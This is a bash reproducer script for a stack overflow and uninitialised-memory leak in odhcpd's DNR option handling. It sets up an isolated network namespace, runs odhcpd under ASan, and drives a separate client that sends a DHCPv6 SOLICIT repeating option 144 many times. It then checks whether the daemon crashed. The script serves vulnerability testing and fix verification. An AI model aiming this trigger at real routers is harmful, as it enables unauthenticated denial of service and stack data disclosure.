#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Copyright (C) 2026 Interpretica Unipessoal Lda
#
# Reproducer for the DNR alloca-in-loop bug (dut/master-fixes/patches/0001).
# A single unauthenticated DHCPv6 SOLICIT whose ORO repeats option 144 N times
# makes odhcpd (with DNR configured) overflow its stack (crash) or return
# kilobytes of uninitialised stack. Against a master-asan build it trips ASan;
# against a master-fixes build odhcpd stays up and the reply is small.
#
# usage: repro.sh <odhcpd> <fake-netifd> <deps-lib> <dnr-client.py> [N]
# Reproduce the DNR-alloca bug: odhcpd with DNR configured, SOLICIT whose ORO
# repeats option 144 N times. Prints odhcpd liveness and any ASan report.
set -u
ODHCPD="$1"; FAKE="$2"; DEPSLIB="$3"; CLIENT="$4"; N="${5:-700}"; BN="$(basename "$ODHCPD")"
NS="dnr_$$"; C=veth-c; S=veth-s; WORK=$(mktemp -d); SOCKDIR=/var/run/ubus
UBUSD="${DEPSLIB%/lib}/sbin/ubusd"
mkdir -p "$WORK/conf"
cat > "$WORK/conf/dhcp" <<CFG
config odhcpd 'odhcpd'
	option maindhcp '0'
	option leasefile '$WORK/odhcpd.leases'
	option leasetrigger '/bin/true'
config dhcp 'lan'
	option interface 'lan'
	option dhcpv6 'server'
	option ra 'server'
	list dnr '10 dns.example.com 2001:db8:1::53'
	option ignore '0'
CFG
nsx() { sudo ip netns exec "$NS" "$@"; }
cleanup() { nsx pkill -x "$BN" 2>/dev/null; nsx pkill -x fake-netifd 2>/dev/null
    nsx pkill -x ubusd 2>/dev/null; sudo rm -f "$SOCKDIR/ubus.sock" 2>/dev/null
    sudo ip netns del "$NS" 2>/dev/null; rm -rf "$WORK"; }
trap cleanup EXIT
sudo ip netns add "$NS"
nsx ip link add "$C" type veth peer name "$S"
nsx sysctl -q net.ipv6.conf.$C.accept_dad=0 net.ipv6.conf.$S.accept_dad=0 net.ipv6.conf.$S.forwarding=1
nsx ip link set lo up; nsx ip link set "$C" mtu 1500 up; nsx ip link set "$S" mtu 1500 up
nsx ip -6 addr add 2001:db8:1::1/64 dev "$S" nodad
for i in $(seq 1 20); do [ "$(nsx ip -6 -o addr show scope link|grep -c inet6)" -ge 2 ] && break; sleep 0.3; done
sudo pkill -x ubusd 2>/dev/null; sudo rm -f "$SOCKDIR/ubus.sock"; sudo mkdir -p "$SOCKDIR"
nsx env LD_LIBRARY_PATH="$DEPSLIB" "$UBUSD" & for i in $(seq 1 20); do [ -S "$SOCKDIR/ubus.sock" ] && break; sleep 0.2; done
nsx env LD_LIBRARY_PATH="$DEPSLIB" "$FAKE" "$S" > "$WORK/fake.log" 2>&1 & sleep 0.5
nsx env ASAN_OPTIONS="abort_on_error=0:detect_leaks=0:log_path=$WORK/asan" LD_LIBRARY_PATH="$DEPSLIB" "$ODHCPD" -c "$WORK/conf" -l 7 > "$WORK/odhcpd.log" 2>&1 & sleep 2.5
echo "bound_547=$(nsx ss -ulnp 2>/dev/null | grep -c ':547')"
nsx python3 -I "$CLIENT" "$C" "$N"
sleep 1
nsx pgrep -x "$BN" >/dev/null 2>&1 && echo "odhcpd_alive=yes" || echo "odhcpd_alive=no"
echo "=== odhcpd log tail ==="; tail -4 "$WORK/odhcpd.log"
echo "=== ASan ==="; cat "$WORK"/asan.* 2>/dev/null | head -40 || echo "(none)"
